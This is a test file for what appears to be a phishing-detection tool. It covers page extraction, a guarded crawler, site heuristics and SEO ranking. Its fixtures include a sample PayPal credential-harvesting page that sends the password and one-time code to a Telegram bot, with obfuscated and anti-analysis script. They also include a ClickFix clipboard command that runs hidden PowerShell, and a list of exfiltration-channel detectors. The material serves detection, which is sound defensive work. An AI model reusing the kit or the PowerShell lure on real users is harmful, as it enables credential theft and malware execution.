import { describe, expect, it } from 'vitest';
import type { SiteCrawl } from '@phishlens/shared';
import { crawlSite } from '../../src/analyzers/sitecrawl/crawl.js';
import { exfilChannel, extractPage, scriptBehaviours } from '../../src/analyzers/sitecrawl/extract.js';
import { siteHeuristics } from '../../src/analyzers/sitecrawl/heuristics.js';
import { deriveSeoRank } from '../../src/engine/seo.js';
import { fakeHttp } from '../fakes.js';
import { brands, codes } from '../helpers.js';
import { scenario } from '../scenario.js';

const opts = { maxPages: 20, maxDepth: 2, concurrency: 3, budgetMs: 5000, timeoutMs: 1000, maxBodyBytes: 65536, allowedPorts: [80, 443, 8080, 8443], brands };
const html = (body: string, status = 200) => ({ status, headers: { 'content-type': 'text/html; charset=utf-8' }, body });

const KIT = `<!doctype html><html lang="en"><head>
<title>PayPal - Log in to your account</title><meta name="robots" content="noindex">
<link rel="icon" href="https://www.paypal.com/favicon.ico">
</head><body>
<img src="https://www.paypalobjects.com/logo.png" alt="PayPal logo"><img src="https://www.paypal.com/images/logo.svg" alt="PayPal">
<h1>Confirm your PayPal account</h1>
<p>Your account has been limited. Verify your password within 24 hours or it will be suspended.</p>
<form action="https://api.telegram.org/bot123:ABC/sendMessage" method="post"><input name="email"><input type="password" name="pass"><input name="otp_code"></form>
<iframe src="https://tracker.example.net/x" style="display:none"></iframe>
<script>document.addEventListener('contextmenu',function(e){e.preventDefault()});eval(atob("aGVsbG8="));</script>
<footer>© 2026 PayPal</footer></body></html>`;

describe('page extraction', () => {
  const ex = extractPage(KIT, 'https://paypa1-secure.example/login', brands);
  it('reads forms, password fields and the collection channel', () => {
    expect(ex.page.hasPasswordField).toBe(true);
    expect(ex.page.forms[0]).toMatchObject({ method: 'post', hasPassword: true, offsite: true, exfilChannel: 'Telegram bot API' });
    expect(ex.page.forms[0]!.sensitiveFields).toContain('one-time code');
  });
  it('finds brand claims, hotlinked brand assets, hidden frames and risky script behaviour', () => {
    expect(ex.page.brandClaims).toEqual(['PayPal']);
    expect(ex.page.brandAssetHosts).toEqual(['www.paypal.com']);
    expect(ex.page.iframes).toEqual([{ src: 'https://tracker.example.net/x', hidden: true }]);
    expect(ex.page.scriptFindings).toEqual(expect.arrayContaining(['anti-analysis', 'obfuscated-script']));
    expect(ex.page.languageSignals).toContain('credential_request');
    expect(ex.page.robotsMeta).toBe('noindex');
  });
  it('does not claim a brand on its own official domain', () => {
    expect(extractPage(KIT, 'https://www.paypal.com/signin', brands).page.brandClaims).toEqual([]);
  });
  it('collects same-host links only and records external hosts separately', () => {
    const e = extractPage('<a href="/a">a</a><a href="https://shop.example/b#x">b</a><a href="https://other.test/c">c</a><a href="javascript:void(0)">j</a><a href="mailto:x@y.z">m</a>', 'https://shop.example/', []);
    expect(e.links.sort()).toEqual(['https://shop.example/a', 'https://shop.example/b']);
    expect(e.page.externalHosts).toEqual(['other.test']);
  });
  it('detects ClickFix and ignores ordinary minified code', () => {
    expect(scriptBehaviours(`navigator.clipboard.writeText("powershell -w hidden -c iex(...)")`, '')).toContain('clickfix');
    expect(scriptBehaviours('', 'Press Win + R, then Ctrl + V and Enter to verify you are human')).toContain('clickfix');
    expect(scriptBehaviours('!function(e,t){var n=e.document;window.requestAnimationFrame(function(){n.title="x"})}(window)', 'Welcome')).toEqual([]);
  });
  it('decodes common named entities in titles', () => {
    expect(extractPage('<title>About Python&trade; &mdash; Docs &amp; FAQ</title>', 'https://x.example/', []).page.title).toBe('About Python™ — Docs & FAQ');
  });
  it('recognises named collection channels', () => {
    expect(exfilChannel('https://discord.com/api/webhooks/1/abc')).toBe('Discord webhook');
    expect(exfilChannel('https://formspree.io/f/xyz')).toBe('Formspree form relay');
    expect(exfilChannel('https://shop.example/checkout')).toBeNull();
  });
});

describe('crawler', () => {
  const site = () =>
    fakeHttp({
      'https://shop.example/': html('<title>Shop</title><a href="/login">Sign in</a><a href="/about">About</a><a href="https://elsewhere.test/x">x</a><a href="http://127.0.0.1/admin">internal</a>'),
      'https://shop.example/login': html('<title>Sign in</title><form action="/session" method="post"><input type="password" name="p"></form><a href="/deep">d</a>'),
      'https://shop.example/about': html('<title>About</title><h1>About us</h1>'),
      'https://shop.example/deep': html('<title>Deep</title><a href="/deeper">dd</a>'),
      'https://shop.example/deeper': html('<title>Too deep</title>'),
      'https://shop.example/robots.txt': { status: 200, headers: { 'content-type': 'text/plain' }, body: 'User-agent: *\nDisallow: /admin\nSitemap: https://shop.example/sitemap.xml' },
      'https://shop.example/sitemap.xml': { status: 200, headers: { 'content-type': 'application/xml' }, body: '<urlset><url><loc>https://shop.example/contact</loc></url></urlset>' },
      'https://shop.example/contact': html('<title>Contact</title>'),
      'https://shop.example/.well-known/security.txt': { status: 200, headers: { 'content-type': 'text/plain' }, body: 'Contact: mailto:security@shop.example' },
    });

  it('crawls the whole host breadth-first within the depth limit, using the sitemap', async () => {
    const http = site();
    const c = await crawlSite('https://shop.example/', http, opts);
    const urls = c.pages.map((p) => p.url);
    expect(urls).toEqual(expect.arrayContaining(['https://shop.example/', 'https://shop.example/login', 'https://shop.example/about', 'https://shop.example/deep', 'https://shop.example/contact']));
    expect(urls).not.toContain('https://shop.example/deeper'); // depth 3 > maxDepth 2
    expect(c.robotsTxt).toMatchObject({ present: true, disallowRules: 1 });
    expect(c.sitemap).toMatchObject({ present: true, urlCount: 1 });
    expect(c.securityTxt).toBe(true);
    expect(c.externalHosts.map((h) => h.host)).toContain('elsewhere.test');
  });

  it('never requests other hosts or internal addresses', async () => {
    const http = site();
    await crawlSite('https://shop.example/', http, opts);
    expect(http.calls.every((u) => u.startsWith('https://shop.example/'))).toBe(true);
  });

  it('respects the page cap', async () => {
    const c = await crawlSite('https://shop.example/', site(), { ...opts, maxPages: 2 });
    expect(c.pages.length).toBeLessThanOrEqual(2);
    expect(c.truncated).toBe(true);
  });

  it('blocks internal start URLs without any request', async () => {
    const http = fakeHttp({});
    const c = await crawlSite('http://127.0.0.1/', http, opts);
    expect(c.status).toBe('blocked');
    expect(http.calls).toEqual([]);
  });

  it('follows same-host redirects but not cross-host ones', async () => {
    const http = fakeHttp({
      'https://shop.example/': { status: 301, headers: { location: '/home' } },
      'https://shop.example/home': html('<title>Home</title>'),
    });
    const c = await crawlSite('https://shop.example/', http, opts);
    expect(c.pages.some((p) => p.url.endsWith('/home') && p.status === 200)).toBe(true);
    const away = fakeHttp({ 'https://shop.example/': { status: 302, headers: { location: 'https://evil.test/' } } });
    const c2 = await crawlSite('https://shop.example/', away, opts);
    expect(away.calls.some((u) => u.startsWith('https://evil.test'))).toBe(false);
    expect(c2.externalHosts.map((h) => h.host)).toContain('evil.test');
  });

  it('reports failure when the host cannot be reached', async () => {
    const c = await crawlSite('https://down.example/', fakeHttp({}), opts);
    expect(c.status).toBe('failed');
  });

  it('builds an SEO profile of the landing page', async () => {
    const c = await crawlSite('https://shop.example/', site(), opts);
    expect(c.seo?.title).toBe('Shop');
    expect(c.seo?.issues).toEqual(expect.arrayContaining(['Missing meta description', 'No canonical URL']));
    expect(c.seo?.hasSitemap).toBe(true);
  });
});

describe('site indicators', () => {
  const crawlOf = async (routes: Parameters<typeof fakeHttp>[0], start: string): Promise<SiteCrawl> => crawlSite(start, fakeHttp(routes), opts);

  it('flags a brand-impersonating credential kit and its collection channel', async () => {
    const c = await crawlOf({ 'https://paypa1-secure.example/login': html(KIT) }, 'https://paypa1-secure.example/login');
    const found = codes(siteHeuristics(c, brands));
    expect(found).toEqual(
      expect.arrayContaining([
        'SITE_BRAND_CLAIM_ON_UNOFFICIAL_DOMAIN',
        'SITE_BRAND_ASSET_HOTLINK',
        'SITE_FORM_EXFIL_CHANNEL',
        'SITE_ANTI_ANALYSIS',
        'SITE_OBFUSCATED_SCRIPT',
        'SITE_HIDDEN_IFRAME',
        'SITE_PRESSURE_LANGUAGE',
        'SITE_NOINDEX_CREDENTIAL_PAGE',
      ]),
    );
    const brandClaim = siteHeuristics(c, brands).find((i) => i.code === 'SITE_BRAND_CLAIM_ON_UNOFFICIAL_DOMAIN')!;
    expect(brandClaim.severity).toBe('high');
  });

  it('treats a brand mention on a page that collects nothing as weak, and ignores third-party mentions', async () => {
    const docs = await crawlOf(
      {
        'https://docs.example/': html('<title>Using the Google Cloud CLI</title><h1>Getting started</h1><p>Contact the Google team or Microsoft support for help.</p><a href="/dl.exe">installer</a>'),
      },
      'https://docs.example/',
    );
    const out = siteHeuristics(docs, brands);
    const claim = out.find((i) => i.code === 'SITE_BRAND_CLAIM_ON_UNOFFICIAL_DOMAIN')!;
    expect(claim.severity).toBe('low');
    expect(docs.pages[0]!.brandClaims).toEqual(['Google']); // headline only; "Microsoft support" is not a claim
    expect(out.filter((i) => i.polarity === 'risk').every((i) => i.severity === 'low')).toBe(true);
  });

  it('stays quiet on an ordinary shop with its own login', async () => {
    const c = await crawlOf(
      {
        'https://shop.example/': html('<title>Shop</title><meta name="description" content="Things"><link rel="canonical" href="https://shop.example/"><h1>Shop</h1><a href="/login">in</a><a href="/about">about</a>'),
        'https://shop.example/login': html('<title>Sign in</title><form action="/session" method="post"><input type="password" name="p"></form>'),
        'https://shop.example/about': html('<title>About</title>'),
      },
      'https://shop.example/',
    );
    const risky = siteHeuristics(c, brands).filter((i) => i.polarity === 'risk');
    expect(risky).toEqual([]);
  });

  it('emits nothing when the crawl did not complete', async () => {
    expect(siteHeuristics(await crawlSite('https://down.example/', fakeHttp({}), opts), brands)).toEqual([]);
  });
});

describe('SEO rank for the investigations list', () => {
  const obs = (status: string, details: Record<string, number | null>, subject = 'example.com') => ({
    provider: 'tranco' as const, providerName: 'Tranco', subject, status: status as never, summary: 's', underlyingSources: [], details,
    fetchedAt: '2026-12-01T00:00:00Z', dataDate: '2026-12-01', cached: false, reference: null,
  });
  it('reports the latest rank for ranked domains', () => {
    expect(deriveSeoRank({ reputation: [obs('popular', { daysRanked: 30, latestRank: 120, bestRank: 100 })] })).toMatchObject({ status: 'ranked', rank: 120, bestRank: 100, domain: 'example.com' });
    expect(deriveSeoRank({ reputation: [obs('not_popular', { daysRanked: 10, latestRank: 540000, bestRank: 500000 })] })).toMatchObject({ status: 'ranked', rank: 540000 });
  });
  it('reports unranked domains and unavailable lookups distinctly', () => {
    expect(deriveSeoRank({ reputation: [obs('not_popular', { daysRanked: 0 })] })?.status).toBe('unranked');
    expect(deriveSeoRank({ reputation: [obs('error', {})] })?.status).toBe('unavailable');
    expect(deriveSeoRank({ reputation: [] })).toBeNull();
  });
  it('flags stale data', () => {
    expect(deriveSeoRank({ reputation: [obs('stale', { daysRanked: 30, latestRank: 9 })] })).toMatchObject({ status: 'ranked', stale: true });
  });
});

describe('pipeline integration', () => {
  it('crawls a submitted bare domain and ties the findings into the verdict', async () => {
    const http = fakeHttp({
      'https://paypa1-secure.example/': html(KIT),
      'https://paypa1-secure.example/robots.txt': { status: 404, body: 'nope' },
    });
    const r = await scenario({ domain: 'paypa1-secure.example' }, { http }, { crawl: true });
    expect(r.codes).toEqual(expect.arrayContaining(['SITE_BRAND_CLAIM_ON_UNOFFICIAL_DOMAIN', 'SITE_FORM_EXFIL_CHANNEL']));
    expect(r.artifacts.siteCrawls?.[0]?.pages.length).toBeGreaterThan(0);
    expect(r.assessment.verdict).not.toBe('benign');
    expect(r.indicators.find((i) => i.code === 'SITE_BRAND_CLAIM_ON_UNOFFICIAL_DOMAIN')?.category).toBe('SITE_CONTENT');
  });

  it('does not crawl when crawling is disabled', async () => {
    const http = fakeHttp({ 'https://shop.example/': html('<title>x</title>') });
    const r = await scenario({ domain: 'shop.example' }, { http }, { crawl: false });
    expect(r.artifacts.siteCrawls ?? []).toEqual([]);
    expect(http.calls.filter((u) => u.startsWith('https://shop.example'))).toEqual([]);
  });

  it('does not crawl when network probes are off', async () => {
    const http = fakeHttp({});
    const r = await scenario({ domain: 'shop.example' }, { http }, { crawl: true, probes: false });
    expect(r.artifacts.siteCrawls ?? []).toEqual([]);
    expect(http.calls).toEqual([]);
  });
});
